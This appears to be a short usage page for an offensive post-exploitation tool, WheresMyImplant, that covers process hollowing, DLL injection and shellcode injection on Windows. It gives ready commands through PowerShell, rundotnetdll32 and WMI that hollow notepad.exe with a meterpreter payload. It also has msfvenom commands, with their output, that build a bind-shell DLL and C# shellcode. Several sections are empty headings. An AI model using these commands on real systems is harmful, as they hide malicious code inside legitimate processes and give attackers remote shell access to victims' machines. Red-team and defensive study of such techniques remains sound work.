# Process Hollowing
## Overview
This technique starts a suspended process, then overwrites the suspended process with a new PE
* PowerShell Usage:<br>
`[System.Reflection.Assembly]::LoadFile("WheresMyImplant.dll")`<br>
`[WheresMyImplant.Implant]::HollowProcess("notepad.exe", "meterpreter.exe")`
* rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Implant,HollowProcess notepad.exe,meterpreter.exe`
* WMI <br>
`Invoke-CimMethod -ClassName Win32_Implant -Name InjectDll -Arguments @{` <br>
     `target = "notepad.exe";`<br> 
     `replacement = "meterpreter.exe";`<br> 
`};`
# Thread Hijacking
* PowerShell
* rundotnetdll32
* WMI
# Dll Injection
`msfvenom -p windows/x64/shell_bind_tcp --format dll --arch x64 > /tmp/bind64.dll`<br>
`No platform was selected, choosing Msf::Module::Platform::Windows from the payload`<br>
`No encoder or badchars specified, outputting raw payload`<br>
`Payload size: 505 bytes`<br>
`Final size of dll file: 5120 bytes`
* PowerShell
* rundotnetdll32
* WMI
# PE Injection
* PowerShell
* rundotnetdll32
* WMI
# Shell Code Injection
`msfvenom -p windows/x64/exec --format csharp CMD=calc.exe`<br>
`No platform was selected, choosing Msf::Module::Platform::Windows from the payload`<br>
`No Arch selected, selecting Arch: x64 from the payload`<br>
`No encoder or badchars specified, outputting raw payload`<br>
`Payload size: 276 bytes`<br>
`Final size of csharp file: 1430 bytes`<br>
`byte[] buf = new byte[276] {0xfc,0x48, ... ,0x65,0x00 };`<br>
* PowerShell
* rundotnetdll32
* WMI